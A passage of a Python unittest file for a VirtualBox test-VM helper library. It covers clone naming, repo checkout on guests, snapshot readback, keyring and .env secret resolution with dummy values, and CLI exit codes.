                                             "himmel_github_token_vm2": "TKN2"})
        self.assertIsNone(err)
        self.assertTrue(any(b"TKN2" in (d or b"") for _, d in pushed))

    def test_vm_clone_scripts_use_the_current_slug(self):
        root = Path(__file__).resolve().parents[2]
        for rel in ("scripts/vm/after-report.sh", "scripts/machine-setup/ubuntu.sh"):
            text = (root / rel).read_text()
            self.assertNotIn("github.com/yotamleo/himmel", text, rel)  # leak-allow: hostname pins that the pre-move slug is gone
            self.assertIn("github.com/yotamleo-org/Himmel.git", text, rel)  # leak-allow: hostname pins the current slug


class TestAfterReportClones(unittest.TestCase):
    """himmel-ar-<n> resolve from the registered VM's NAT rule; user/pass come from the source VM."""

    SHOWVMINFO_AR2 = 'name="himmel-ar-2"\nForwarding(0)="ssh,tcp,127.0.0.1,2233,,22"\n'

    def setUp(self):
        envp = mock.patch.dict(os.environ, {"ubuntu_vm_user": "osboxes", "ubuntu_vm_pass": "pw",
                                            "HIMMEL_VM_AR_SOURCE_VM": "",
                                            "HIMMEL_VM_MODE_CONFIG": "/nonexistent/config.json"}, clear=False)
        envp.start(); self.addCleanup(envp.stop)
        dp = mock.patch.object(vmsdk, "_load_dotenv_into_env")
        dp.start(); self.addCleanup(dp.stop)

    def _ar(self, name="himmel-ar-2", info=None, ar_max=None):
        env = {"HIMMEL_VM_AR_MAX": str(2 if ar_max is None else ar_max)}
        with mock.patch.dict(os.environ, env, clear=False), \
             mock.patch.object(vmsdk.vbox, "_info", return_value=info or self.SHOWVMINFO_AR2):
            return vmsdk.VM(name)

    def test_ar_clone_resolves_port_from_nat_rule_and_user_from_ubuntu_new(self):
        vm = self._ar()
        self.assertEqual(vm.port, 2233)
        self.assertEqual(vm.host, "127.0.0.1")
        self.assertEqual(vm.os, "ubuntu")
        self.assertEqual(vm.user, "himmel")
        self.assertEqual(vm.password, "pw")

    def _source_registry(self, source):
        reg = json.loads(vmsdk._REGISTRY.read_text())
        reg["customsrc"] = {"os": "ubuntu", "ssh_port": 2299,
                            "user_env": "custom_vm_user", "pass_env": "custom_vm_pass"}
        env = {"HIMMEL_VM_AR_SOURCE_VM": source, "custom_vm_user": "builder", "custom_vm_pass": "pw2"}
        for p in (mock.patch.object(vmsdk, "_load_registry", return_value=reg),
                  mock.patch.dict(os.environ, env, clear=False)):
            p.start(); self.addCleanup(p.stop)

    def test_ar_clone_takes_the_account_of_its_source_vm(self):
        self._source_registry("customsrc")
        vm = self._ar()
        self.assertEqual((vm.user, vm.password, vm.port), ("builder", "pw2", 2233))

    def _pool_source_config(self, source):
        tmp = tempfile.TemporaryDirectory(); self.addCleanup(tmp.cleanup)
        cfg = Path(tmp.name) / "config.json"
        cfg.write_text(json.dumps({"vm": {"pool": {"source": source}}}))
        p = mock.patch.dict(os.environ, {"HIMMEL_VM_MODE_CONFIG": str(cfg)}, clear=False)
        p.start(); self.addCleanup(p.stop)

    def test_ar_clone_takes_the_account_of_the_configured_pool_source(self):
        self._source_registry("")
        self._pool_source_config("customsrc")
        vm = self._ar()
        self.assertEqual((vm.user, vm.password, vm.port), ("builder", "pw2", 2233))
        os.environ["HIMMEL_VM_AR_SOURCE_VM"] = "ubuntu_new"
        self.assertEqual(self._ar().user, "himmel")

    def test_bvl_clone_takes_the_environment_source_not_the_pool_source(self):
        info = 'name="himmel-bvl-1"\nForwarding(0)="ssh,tcp,127.0.0.1,2244,,22"\n'
        self._source_registry("")
        self._pool_source_config("customsrc")
        with mock.patch.dict(os.environ, {"HIMMEL_VM_BVL_MAX": "2"}, clear=False), \
             mock.patch.object(vmsdk.vbox, "_info", return_value=info):
            self.assertEqual(vmsdk.VM("himmel-bvl-1").user, "himmel")
            os.environ["HIMMEL_VM_AR_SOURCE_VM"] = "customsrc"
            vm = vmsdk.VM("himmel-bvl-1")
            self.assertEqual((vm.user, vm.password, vm.port), ("builder", "pw2", 2244))

    def test_ar_clone_of_an_unregistered_source_vm_is_unknown(self):
        self._source_registry("nosuchvm")
        with self.assertRaises(vmsdk.VMError) as cm:
            self._ar()
        self.assertIn("unknown VM", str(cm.exception))

    def test_ar_clone_beyond_max_is_unknown(self):
        with self.assertRaises(vmsdk.VMError):
            self._ar("himmel-ar-3", ar_max=2)

    def test_ar_clone_zero_and_non_canonical_numbers_are_unknown(self):
        for bad in ("himmel-ar-0", "himmel-ar-x", "himmel-ar-02"):
            with self.subTest(bad), self.assertRaises(vmsdk.VMError):
                self._ar(bad)

    def test_ar_clone_without_ssh_rule_fails_loudly(self):
        with self.assertRaises(vmsdk.VMError) as cm:
            self._ar(info='name="himmel-ar-2"\n')
        self.assertIn("NAT", str(cm.exception))

    def test_ar_clone_unregistered_vm_fails_loudly(self):
        with mock.patch.object(vmsdk.vbox, "_info", side_effect=vmsdk.vbox.VBoxError("showvminfo failed")):
            with self.assertRaises(vmsdk.VMError):
                vmsdk.VM("himmel-ar-2")


class TestBuilderLoopClones(unittest.TestCase):
    """himmel-bvl-<n> resolve like himmel-ar-<n>, each name with its own maximum."""

    def setUp(self):
        envp = mock.patch.dict(os.environ, {"ubuntu_vm_user": "osboxes", "ubuntu_vm_pass": "pw",
                                            "HIMMEL_VM_AR_SOURCE_VM": "",
                                            "HIMMEL_VM_MODE_CONFIG": "/nonexistent/config.json"}, clear=False)
        envp.start(); self.addCleanup(envp.stop)
        dp = mock.patch.object(vmsdk, "_load_dotenv_into_env")
        dp.start(); self.addCleanup(dp.stop)

    def _vm(self, name, ar_max="2", bvl_max="2", port=2244):
        info = f'name="{name}"\nForwarding(0)="ssh,tcp,127.0.0.1,{port},,22"\n'
        env = {"HIMMEL_VM_AR_MAX": ar_max, "HIMMEL_VM_BVL_MAX": bvl_max}
        with mock.patch.dict(os.environ, env, clear=False), \
             mock.patch.object(vmsdk.vbox, "_info", return_value=info):
            return vmsdk.VM(name)

    def test_bvl_clone_resolves_port_from_nat_rule_and_user_from_ubuntu_new(self):
        vm = self._vm("himmel-bvl-2")
        self.assertEqual((vm.port, vm.host, vm.os, vm.user, vm.password), (2244, "127.0.0.1", "ubuntu", "himmel", "pw"))

    def test_bvl_clone_beyond_its_own_max_is_unknown(self):
        with self.assertRaises(vmsdk.VMError):
            self._vm("himmel-bvl-3", bvl_max="2")

    def test_bvl_max_does_not_widen_the_ar_range_and_the_reverse(self):
        with self.assertRaises(vmsdk.VMError):
            self._vm("himmel-ar-3", ar_max="2", bvl_max="9")
        with self.assertRaises(vmsdk.VMError):
            self._vm("himmel-bvl-3", ar_max="9", bvl_max="2")
        self.assertEqual(self._vm("himmel-bvl-3", ar_max="2", bvl_max="3").port, 2244)
        self.assertEqual(self._vm("himmel-ar-3", ar_max="3", bvl_max="2").port, 2244)

    def test_bvl_clone_zero_and_non_canonical_numbers_are_unknown(self):
        for bad in ("himmel-bvl-0", "himmel-bvl-x", "himmel-bvl-02"):
            with self.subTest(bad), self.assertRaises(vmsdk.VMError):
                self._vm(bad)

    def test_bad_bvl_max_names_its_own_variable(self):
        with self.assertRaises(vmsdk.VMError) as cm:
            self._vm("himmel-bvl-1", bvl_max="x")
        self.assertIn("HIMMEL_VM_BVL_MAX", str(cm.exception))

    def test_bvl_clone_without_ssh_rule_names_the_loop_script(self):
        with mock.patch.dict(os.environ, {"HIMMEL_VM_BVL_MAX": "2"}, clear=False), \
             mock.patch.object(vmsdk.vbox, "_info", return_value='name="himmel-bvl-1"\n'):
            with self.assertRaises(vmsdk.VMError) as cm:
                vmsdk.VM("himmel-bvl-1")
        self.assertIn("builder-vm-loop.sh", str(cm.exception))


class TestCloneOnExistingCheckout(unittest.TestCase):
    """clone onto a leftover ~/himmel checkout fetches and checks out the ref."""

    def setUp(self):
        envp = mock.patch.dict(os.environ,
            {"ubuntu_vm_user": "u", "ubuntu_vm_pass": "p", "himmel_github_token_vm": "TKN"}, clear=False)
        envp.start(); self.addCleanup(envp.stop)
        dp = mock.patch.object(vmsdk, "_load_dotenv_into_env")
        dp.start(); self.addCleanup(dp.stop)
        pp = mock.patch.object(vmsdk.VM, "push_file", new=lambda vm_self, local, remote, data=None, **kw: remote)
        pp.start(); self.addCleanup(pp.stop)

    def _run_with(self, git_repo, dirty=False):
        calls = []
        def fake_run(cmd, **kw):
            calls.append(cmd)
            if cmd.startswith("test -e"):
                return (0, "")
            if "mktemp" in cmd:
                return (0, "/tmp/tok.X")
            if "rev-parse --is-inside-work-tree" in cmd:
                return (0, "true") if git_repo else (128, "fatal: not a git repository")
            if "status --porcelain" in cmd:
                return (0, " M README.md\n" if dirty else "")
            return (0, "")
        return calls, fake_run

    def test_existing_git_checkout_is_fetched_and_checked_out(self):
        vm = vmsdk.VM("ubuntu_new")
        calls, fake_run = self._run_with(git_repo=True)
        with mock.patch.object(vm, "run", side_effect=fake_run):
            dest = vm.clone_himmel(ref="dca4d345640a0ce0030fe626f1ae011f957634a1")
        self.assertEqual(dest, "~/himmel")
        joined = "\n".join(calls)
        self.assertIn(" fetch ", joined)
        self.assertIn("checkout --detach --no-overwrite-ignore FETCH_HEAD", joined)
        self.assertNotIn(" clone ", joined)

    def test_existing_non_git_dest_still_refuses(self):
        vm = vmsdk.VM("ubuntu_new")
        _, fake_run = self._run_with(git_repo=False)
        with mock.patch.object(vm, "run", side_effect=fake_run):
            with self.assertRaises(vmsdk.VMError):
                vm.clone_himmel()

    def test_existing_dirty_checkout_still_refuses(self):
        vm = vmsdk.VM("ubuntu_new")
        calls, fake_run = self._run_with(git_repo=True, dirty=True)
        with mock.patch.object(vm, "run", side_effect=fake_run):
            with self.assertRaises(vmsdk.VMError):
                vm.clone_himmel()
        self.assertNotIn("checkout", "\n".join(calls))

    def test_existing_checkout_never_persists_the_token(self):
        vm = vmsdk.VM("ubuntu_new")
        calls, fake_run = self._run_with(git_repo=True)
        with mock.patch.object(vm, "run", side_effect=fake_run):
            vm.clone_himmel(ref="main")
        fetches = [c for c in calls if " fetch " in c]
        self.assertTrue(fetches)
        for c in fetches:
            self.assertIn("GIT_ASKPASS=", c)
        for c in calls:
            self.assertNotIn("TKN", c)
            self.assertNotIn("x-access-token", c)
        self.assertFalse([c for c in calls if "set-url" in c])
        self.assertTrue(any(c.startswith("rm -rf ") and "/tmp/tok.X" in c for c in calls))


class TestProvisionE2E(unittest.TestCase):
    def _ubuntu(self):
        with mock.patch.dict(os.environ,
                             {"ubuntu_vm_user": "osboxes", "ubuntu_vm_pass": "pw"}, clear=False):
            with mock.patch.object(vmsdk, "_load_dotenv_into_env"):
                return vmsdk.VM("ubuntu_new")

    def _windows(self):
        with mock.patch.dict(os.environ,
                             {"windows_vm_user": "demo", "windows_vm_pass": "pw"}, clear=False):
            with mock.patch.object(vmsdk, "_load_dotenv_into_env"):
                with _windows_guest_registry():
                    return vmsdk.VM("winguest")

    def test_provision_ubuntu_shells_setup_script(self):
        vm = self._ubuntu()
        with mock.patch.object(vmsdk.subprocess, "run",
                               return_value=mock.Mock(returncode=0)) as sr:
            vm.provision()
        argv = sr.call_args[0][0]
        self.assertIn("ubuntu-vm-setup.py", " ".join(argv))
        self.assertIn("--vm-name", argv)
        self.assertIn("ubuntu_new", argv)

    def test_provision_raises_on_failure(self):
        vm = self._ubuntu()
        with mock.patch.object(vmsdk.subprocess, "run",
                               return_value=mock.Mock(returncode=1)):
            with self.assertRaises(vmsdk.VMError):
                vm.provision()

    def test_provision_windows_guest_refused_without_shelling_out(self):
        vm = self._windows()
        with mock.patch.object(vmsdk.subprocess, "run") as sr:
            with self.assertRaises(vmsdk.VMError) as cm:
                vm.provision()
        self.assertIn(f"on {vm.os} guest", str(cm.exception))
        self.assertIn("only ubuntu", str(cm.exception))
        sr.assert_not_called()

    def test_run_e2e_ubuntu_passes_user_at_localhost(self):
        vm = self._ubuntu()
        with mock.patch.object(vmsdk.subprocess, "run",
                               return_value=mock.Mock(returncode=0)) as sr:
            rc = vm.run_e2e()
        self.assertEqual(rc, 0)
        argv = sr.call_args[0][0]
        self.assertIn("test-install-symmetry-vm.sh", " ".join(argv))
        self.assertIn("himmel@localhost", argv)
        self.assertIn("2222", [str(a) for a in argv])
        for a in argv[1:]:
            self.assertNotIn("\\", str(a))
        self.assertEqual(sr.call_args.kwargs.get("cwd"),
                         str(Path(vmsdk.__file__).resolve().parents[2]))
        self.assertEqual(sr.call_args.kwargs["env"]["HIMMEL_VM_E2E_VM"], vm.name)
        self.assertEqual(sr.call_args.kwargs["stdin"], subprocess.DEVNULL)

    def test_run_e2e_windows_not_implemented(self):
        vm = self._windows()
        with self.assertRaises(NotImplementedError):
            vm.run_e2e()


_SHOWVMINFO_SNAP = 'name="ubuntu_new"\nVMState="poweroff"\nCurrentSnapshotName="suite-ready-v4"\nCurrentSnapshotUUID="92a7e71a-6dbd-48a9-bda3-fc1ef1dadfc7"\n'
_RUNNINGVMS_EMPTY = ""
_RUNNINGVMS_UP = '"ubuntu_new" {1482f800-d810-43b9-80c9-29baa40b8c52}\n'


class TestReadback(unittest.TestCase):
    """Every state-changing verb reads its own result back."""

    def setUp(self):
        import tempfile
        home = tempfile.mkdtemp()
        self.addCleanup(lambda: shutil.rmtree(home, ignore_errors=True))
        env = mock.patch.dict(os.environ, {"HOME": home})
        env.start()
        self.addCleanup(env.stop)

    def _vm(self):
        with mock.patch.dict(os.environ,
                             {"ubuntu_vm_user": "osboxes", "ubuntu_vm_pass": "pw"}, clear=False):
            with mock.patch.object(vmsdk, "_load_dotenv_into_env"):
                return vmsdk.VM("ubuntu_new")

    def _run(self, out):
        return mock.patch.object(vmsdk.vbox, "_run", return_value=(0, out))

    def test_restore_readback_mismatch_fails_loud(self):
        vm = self._vm()
        with mock.patch.object(vmsdk.vbox, "restore_snapshot"), self._run(_SHOWVMINFO_SNAP):
            with self.assertRaises(vmsdk.VMError) as cm:
                vm.restore("clean")
        self.assertIn("suite-ready-v4", str(cm.exception))
        self.assertIn("clean", str(cm.exception))

    def test_restore_readback_match_passes(self):
        vm = self._vm()
        with mock.patch.object(vmsdk.vbox, "restore_snapshot"), self._run(_SHOWVMINFO_SNAP):
            vm.restore("suite-ready-v4")

    def test_up_not_running_after_ensure_fails_loud(self):
        vm = self._vm()
        with mock.patch.object(vmsdk.vbox, "ensure_running"), \
             mock.patch.object(vmsdk.vbox, "wait_for_ssh", return_value="SSH-2.0-x"), \
             self._run(_RUNNINGVMS_EMPTY):
            with self.assertRaises(vmsdk.VMError):
                vm.up()

    def test_up_running_passes(self):
        vm = self._vm()
        with mock.patch.object(vmsdk.vbox, "ensure_running"), \
             mock.patch.object(vmsdk.vbox, "wait_for_ssh", return_value="SSH-2.0-x"), \
             self._run(_RUNNINGVMS_UP):
            self.assertEqual(vm.up(), "SSH-2.0-x")

    def test_down_still_running_fails_loud(self):
        vm = self._vm()
        with mock.patch.object(vmsdk.vbox, "power_off"), self._run(_RUNNINGVMS_UP):
            with self.assertRaises(vmsdk.VMError):
                vm.down()

    def test_down_off_passes(self):
        vm = self._vm()
        with mock.patch.object(vmsdk.vbox, "power_off"), self._run(_RUNNINGVMS_EMPTY):
            vm.down()

    def _run_rc(self, rc, out="VBoxSVC wedged"):
        return mock.patch.object(vmsdk.vbox, "_run", return_value=(rc, out))

    def test_up_runningvms_rc_nonzero_fails_loud(self):
        vm = self._vm()
        with mock.patch.object(vmsdk.vbox, "ensure_running"), \
             mock.patch.object(vmsdk.vbox, "wait_for_ssh", return_value="SSH-2.0-x"), \
             self._run_rc(1):
            with self.assertRaises(vmsdk.VMError):
                vm.up()

    def test_down_runningvms_rc_nonzero_fails_loud(self):
        vm = self._vm()
        with mock.patch.object(vmsdk.vbox, "power_off"), self._run_rc(1):
            with self.assertRaises(vmsdk.VMError):
                vm.down()

    def test_restore_showvminfo_rc_nonzero_raises_vmerror(self):
        vm = self._vm()
        with mock.patch.object(vmsdk.vbox, "restore_snapshot"), self._run_rc(1):
            with self.assertRaises(vmsdk.VMError):
                vm.restore("clean")

    def test_restore_missing_current_snapshot_fails_loud(self):
        vm = self._vm()
        with mock.patch.object(vmsdk.vbox, "restore_snapshot"), \
             self._run('name="ubuntu_new"\nVMState="poweroff"\n'):
            with self.assertRaises(vmsdk.VMError) as cm:
                vm.restore("clean")
        self.assertIn("None", str(cm.exception))

    def test_snapshot_readback_mismatch_fails_loud(self):
        vm = self._vm()
        with mock.patch.object(vmsdk.vbox, "take_snapshot"), self._run(_SHOWVMINFO_SNAP):
            with self.assertRaises(vmsdk.VMError):
                vm.snapshot("clean", skip_secret_scan=True)

    def test_snapshot_readback_match_passes(self):
        vm = self._vm()
        with mock.patch.object(vmsdk.vbox, "take_snapshot"), self._run(_SHOWVMINFO_SNAP):
            vm.snapshot("suite-ready-v4", skip_secret_scan=True)

    def test_snapshot_showvminfo_rc_nonzero_raises_vmerror(self):
        vm = self._vm()
        with mock.patch.object(vmsdk.vbox, "take_snapshot"), self._run_rc(1):
            with self.assertRaises(vmsdk.VMError):
                vm.snapshot("clean", skip_secret_scan=True)

    def test_cli_restore_mismatch_exit_1(self):
        with mock.patch.dict(os.environ,
                             {"ubuntu_vm_user": "u", "ubuntu_vm_pass": "p"}, clear=False), \
             mock.patch.object(vmsdk, "_load_dotenv_into_env"), \
             mock.patch.object(vmsdk.vbox, "restore_snapshot"), \
             self._run(_SHOWVMINFO_SNAP):
            self.assertEqual(vmsdk.main(["ubuntu_new", "restore", "clean"]), 1)


@unittest.skipIf(sys.platform == "darwin", "the resolver skips the keyring on Darwin")
class TestResolveSecrets(unittest.TestCase):
    """The Python door to himmel-secrets (rows S0-R5, S0-R2)."""

    def setUp(self):
        _kreset()
        self.tmp = Path(tempfile.mkdtemp(prefix="vmsdk-s0b."))
        self.addCleanup(shutil.rmtree, self.tmp, ignore_errors=True)
        env = mock.patch.dict(os.environ)
        env.start()
        self.addCleanup(env.stop)
        for k in vmsdk.PAT_ENVS:
            os.environ.pop(k, None)

    def test_resolve_secrets_serves_a_keyring_only_name(self):
        _kput("S0B_DUMMY_A", "dummy=with=equals")
        got = vmsdk.resolve_secrets(self.tmp, ["S0B_DUMMY_A", "S0B_DUMMY_NONE"])
        self.assertEqual(got, {"S0B_DUMMY_A": "dummy=with=equals"})

    def test_resolve_secrets_no_names_runs_nothing(self):
        self.assertEqual(vmsdk.resolve_secrets(self.tmp, []), {})
        self.assertEqual(Path(_KSTUB_LOG).read_text(), "")

    def test_s0_r5_load_dotenv_into_env_reads_a_keyring_only_pat(self):
        _kput("himmel_github_token_vm", "dummy-pat-s0")
        with mock.patch.object(vmsdk, "_env_path", return_value=self.tmp / ".env"):
            vmsdk._load_dotenv_into_env(list(vmsdk.PAT_ENVS))
        self.assertEqual(os.environ.get("himmel_github_token_vm"), "dummy-pat-s0")
        log = Path(_KSTUB_LOG).read_text()
        self.assertIn("secret-tool lookup", log)
        self.assertNotIn("dummy-pat-s0", log)

    def test_s0_r2_keyring_wins_over_dotenv(self):
        _kput("himmel_github_token_vm", "dummy-from-keyring")
        (self.tmp / ".env").write_text("himmel_github_token_vm=dummy-from-dotenv\n")
        with mock.patch.object(vmsdk, "_env_path", return_value=self.tmp / ".env"):
            vmsdk._load_dotenv_into_env(["himmel_github_token_vm"])
        self.assertEqual(os.environ["himmel_github_token_vm"], "dummy-from-keyring")

    def test_dotenv_stays_the_last_fallback(self):
        (self.tmp / ".env").write_text("himmel_github_token_vm2=dummy-from-dotenv\n")
        with mock.patch.object(vmsdk, "_env_path", return_value=self.tmp / ".env"):
            vmsdk._load_dotenv_into_env(["himmel_github_token_vm2"])
        self.assertEqual(os.environ["himmel_github_token_vm2"], "dummy-from-dotenv")

    def test_ubuntu_vm_setup_reads_a_keyring_only_login(self):
        try:
            import dotenv
            import paramiko  # noqa: F401 - the provisioner imports it at load
        except ImportError:
            self.skipTest("python-dotenv or paramiko not installed")
        import importlib.util
        _kput("ubuntu_vm_user", "dummy-user-s0")
        _kput("ubuntu_vm_pass", "dummy-pass-s0")
        for k in ("ubuntu_vm_user", "ubuntu_vm_pass"):
            os.environ.pop(k, None)
        path = Path(__file__).resolve().parents[1] / "machine-setup" / "ubuntu-vm-setup.py"
        spec = importlib.util.spec_from_file_location("ubuntu_vm_setup_s0b", path)
        mod = importlib.util.module_from_spec(spec)
        with mock.patch.object(dotenv, "find_dotenv", return_value=str(self.tmp / ".env")):
            spec.loader.exec_module(mod)
        self.assertEqual((mod.USER, mod.PASS), ("dummy-user-s0", "dummy-pass-s0"))

    def _assert_falls_back_to_dotenv(self):
        (self.tmp / ".env").write_text("himmel_github_token_vm=dummy-from-dotenv\n")
        self.assertEqual(vmsdk.resolve_secrets(self.tmp, ["himmel_github_token_vm"]), {})
        with mock.patch.object(vmsdk, "_env_path", return_value=self.tmp / ".env"):
            vmsdk._load_dotenv_into_env(["himmel_github_token_vm"])
        self.assertEqual(os.environ["himmel_github_token_vm"], "dummy-from-dotenv")

    def test_a_missing_helper_returns_nothing_and_dotenv_serves(self):
        with mock.patch.object(vmsdk, "_RESOLVER", self.tmp / "no-such-himmel-secrets"):
            self._assert_falls_back_to_dotenv()

    def test_a_helper_timeout_returns_nothing_and_dotenv_serves(self):
        boom = vmsdk.subprocess.TimeoutExpired(cmd="bash", timeout=10)
        with mock.patch.object(vmsdk.subprocess, "run", side_effect=boom) as run:
            self._assert_falls_back_to_dotenv()
        self.assertEqual(run.call_args.kwargs.get("timeout"), 10)

    def test_a_helper_oserror_returns_nothing_and_dotenv_serves(self):
        with mock.patch.object(vmsdk.subprocess, "run", side_effect=OSError("exec failed")):
            self._assert_falls_back_to_dotenv()

    def test_a_value_is_never_on_argv(self):
        _kput("himmel_github_token_vm", "dummy-argv-s0")
        with mock.patch.object(vmsdk.subprocess, "run", wraps=vmsdk.subprocess.run) as run:
            vmsdk.resolve_secrets(self.tmp, ["himmel_github_token_vm"])
        self.assertNotIn("dummy-argv-s0", " ".join(run.call_args.args[0]))

    def test_a_live_env_value_still_wins(self):
        _kput("himmel_github_token_vm", "dummy-from-keyring")
        os.environ["himmel_github_token_vm"] = "dummy-live"
        with mock.patch.object(vmsdk, "_env_path", return_value=self.tmp / ".env"):
            vmsdk._load_dotenv_into_env(["himmel_github_token_vm"])
        self.assertEqual(os.environ["himmel_github_token_vm"], "dummy-live")


class TestDeclaredDeps(unittest.TestCase):
    """A clean checkout can act on the missing-dependency error."""

    def test_missing_dotenv_names_the_uv_invocation(self):
        with mock.patch.dict(sys.modules, {"dotenv": None}):
            with self.assertRaises(vmsdk.VMError) as cm:
                vmsdk._load_dotenv_into_env(["X"])
        self.assertIn("uv run scripts/lib/vmsdk.py", str(cm.exception))

    def test_missing_paramiko_names_the_uv_invocation(self):
        vm = TestReadback._vm(self)
        with mock.patch.dict(sys.modules, {"paramiko": None}):
            with self.assertRaises(vmsdk.VMError) as cm:
                vm.ssh()
        self.assertIn("uv run scripts/lib/vmsdk.py", str(cm.exception))

    def test_pep723_block_bounds_both_deps(self):
        src = Path(vmsdk.__file__).read_text()
        m = re.search(r"^# /// script\n((?:#.*\n)+?)# ///$", src, re.M)
        self.assertIsNotNone(m, "vmsdk.py has no PEP 723 script block")
        block = m.group(1)
        self.assertRegex(block, r'"paramiko>=[\d.]+,<\d+"')
        self.assertRegex(block, r'"python-dotenv>=[\d.]+,<\d+"')


class TestCLI(unittest.TestCase):
    def test_unknown_command_exit_2(self):
        with mock.patch.dict(os.environ,
                             {"ubuntu_vm_user": "u", "ubuntu_vm_pass": "p"}, clear=False):
            with mock.patch.object(vmsdk, "_load_dotenv_into_env"):
                rc = vmsdk.main(["ubuntu_new", "bogus"])
        self.assertEqual(rc, 2)

    def test_no_args_exit_2(self):
        self.assertEqual(vmsdk.main([]), 2)

    def test_e2e_propagates_rc(self):
        with mock.patch.dict(os.environ,
                             {"ubuntu_vm_user": "u", "ubuntu_vm_pass": "p"}, clear=False):
            with mock.patch.object(vmsdk, "_load_dotenv_into_env"):
                with mock.patch.object(vmsdk.VM, "run_e2e", return_value=3):
                    rc = vmsdk.main(["ubuntu_new", "e2e"])
        self.assertEqual(rc, 3)

    def test_e2e_windows_not_implemented_exit_4(self):
        with mock.patch.dict(os.environ,
                             {"windows_vm_user": "d", "windows_vm_pass": "p"}, clear=False):
            with mock.patch.object(vmsdk, "_load_dotenv_into_env"):
                with _windows_guest_registry():
                    rc = vmsdk.main(["winguest", "e2e"])
        self.assertEqual(rc, 4)

    def test_baseline_prints_indicator(self):
        with mock.patch.dict(os.environ,
                             {"ubuntu_vm_user": "u", "ubuntu_vm_pass": "p"}, clear=False):
            with mock.patch.object(vmsdk, "_load_dotenv_into_env"):
                with mock.patch.object(vmsdk.VM, "baseline", return_value="restored") as b:
                    rc = vmsdk.main(["ubuntu_new", "baseline", "clean"])
        self.assertEqual(rc, 0)
        b.assert_called_once_with("clean")

    def test_operational_vmerror_exit_1(self):
        with mock.patch.dict(os.environ,
                             {"ubuntu_vm_user": "u", "ubuntu_vm_pass": "p"}, clear=False):
            with mock.patch.object(vmsdk, "_load_dotenv_into_env"):
                with mock.patch.object(vmsdk.VM, "_assert_test_vm"), \
                     mock.patch.object(vmsdk.VM, "clone_himmel",
                                       side_effect=vmsdk.VMError("dest exists")):
                    rc = vmsdk.main(["ubuntu_new", "clone"])
        self.assertEqual(rc, 1)

    def test_clone_runs_after_the_test_vm_proof(self):
        with mock.patch.dict(os.environ,
                             {"ubuntu_vm_user": "u", "ubuntu_vm_pass": "p"}, clear=False):
            with mock.patch.object(vmsdk, "_load_dotenv_into_env"):
                order = mock.Mock()
                with mock.patch.object(vmsdk.VM, "_assert_test_vm") as a, \
                     mock.patch.object(vmsdk.VM, "clone_himmel", return_value="~/himmel") as c:
                    order.attach_mock(a, "proof")
                    order.attach_mock(c, "clone")
                    rc = vmsdk.main(["ubuntu_new", "clone", "main"])
        self.assertEqual(rc, 0)
        self.assertEqual(order.mock_calls, [mock.call.proof(), mock.call.clone(ref="main")])

    def test_clone_refuses_a_vm_that_is_not_a_running_test_vm(self):
        with mock.patch.dict(os.environ,
                             {"ubuntu_vm_user": "u", "ubuntu_vm_pass": "p"}, clear=False):
            with mock.patch.object(vmsdk, "_load_dotenv_into_env"):
                with mock.patch.object(vmsdk, "_running_vms", return_value=[]), \
                     mock.patch.object(vmsdk.VM, "clone_himmel") as c:
                    rc = vmsdk.main(["ubuntu_new", "clone"])
        self.assertEqual(rc, 1)
        c.assert_not_called()


class TestSyncRepo(unittest.TestCase):
    def setUp(self):
        import tempfile
        home = tempfile.mkdtemp()
        self.addCleanup(lambda: shutil.rmtree(home, ignore_errors=True))
        env = mock.patch.dict(os.environ, {"HOME": home})
        env.start()
        self.addCleanup(env.stop)

    def _vm(self):
        with mock.patch.dict(os.environ,
                             {"ubuntu_vm_user": "osboxes", "ubuntu_vm_pass": "pw"}, clear=False):
            with mock.patch.object(vmsdk, "_load_dotenv_into_env"):
                return vmsdk.VM("ubuntu_new")

    def _captured_argv(self, vm, local_root, **kw):
        """Run sync_repo with a mocked subprocess.run and return the argv passed to it."""
        calls = []
        def fake_run(argv, **kwargs):
            calls.append(argv)
            return mock.Mock(returncode=0, stderr="")
        with mock.patch.object(vmsdk.subprocess, "run", side_effect=fake_run), \
             mock.patch.object(vm, "run", return_value=(0, "")):
            vm.sync_repo(local_root, **kw)
        self.assertEqual(len(calls), 1)
        return calls[0]

    def test_command_contains_dest_mkdir_and_tar_extract(self):
        vm = self._vm()
        argv = self._captured_argv(vm, r"C:\Users\x\himmel")
        joined = " ".join(str(a) for a in argv)
        self.assertIn("mkdir -p ~/github/himmel", joined)
        self.assertIn("tar xzf - -C ~/github/himmel", joined)

    def test_command_contains_key_flag_and_batchmode(self):
        vm = self._vm()
        argv = self._captured_argv(vm, r"C:\Users\x\himmel")
        joined = " ".join(str(a) for a in argv)
        self.assertIn("-i ", joined)
        self.assertIn("BatchMode=yes", joined)

    def test_command_contains_default_excludes(self):
        vm = self._vm()
        argv = self._captured_argv(vm, r"C:\Users\x\himmel")
        joined = " ".join(str(a) for a in argv)
        self.assertIn("--exclude=.git", joined)
        self.assertIn("--exclude=node_modules", joined)
        self.assertIn("--exclude=.claude/worktrees", joined)

    def test_command_excludes_dotenv_secrets(self):
        """`.env` (VM creds + GitHub PAT) must never be tar'd to the guest."""
        vm = self._vm()
        argv = self._captured_argv(vm, r"C:\Users\x\himmel")
        joined = " ".join(str(a) for a in argv)
        self.assertIn("--exclude=.env", joined)
        self.assertIn("--exclude=.env.*", joined)

    def test_no_backslashes_in_command_for_windows_path(self):
        """Forward-slash conversion must cover both key and local_root."""
        vm = self._vm()
        argv = self._captured_argv(vm, r"C:\Users\x\himmel")
        pipe_str = str(argv[-1])
        self.assertNotIn("\\", pipe_str,
                         msg=f"backslash found in pipe string: {pipe_str!r}")

    def test_custom_dest_is_used(self):
        vm = self._vm()
        argv = self._captured_argv(vm, r"C:\Users\x\himmel", dest="~/myrepo")
        joined = " ".join(str(a) for a in argv)
        self.assertIn("mkdir -p ~/myrepo", joined)
        self.assertIn("tar xzf - -C ~/myrepo", joined)

    def test_nonzero_returncode_raises_environment_error(self):
        vm = self._vm()
        def fake_run(argv, **kwargs):
            return mock.Mock(returncode=255, stderr=b"publickey denied")
        with mock.patch.object(vmsdk.subprocess, "run", side_effect=fake_run):
            with self.assertRaises(EnvironmentError):
                vm.sync_repo(r"C:\Users\x\himmel")

    def test_returns_dest_on_success(self):
        vm = self._vm()
        with mock.patch.object(vmsdk.subprocess, "run",
                               return_value=mock.Mock(returncode=0, stderr="")), \
             mock.patch.object(vm, "run", return_value=(0, "")):
            result = vm.sync_repo(r"C:\Users\x\himmel")
        self.assertEqual(result, "~/github/himmel")


class TestKnownHostsReset(unittest.TestCase):
    """A snapshot restore regenerates the guest host key, so
    sync_repo trusts a per-VM known_hosts file that restore() resets. Host-key
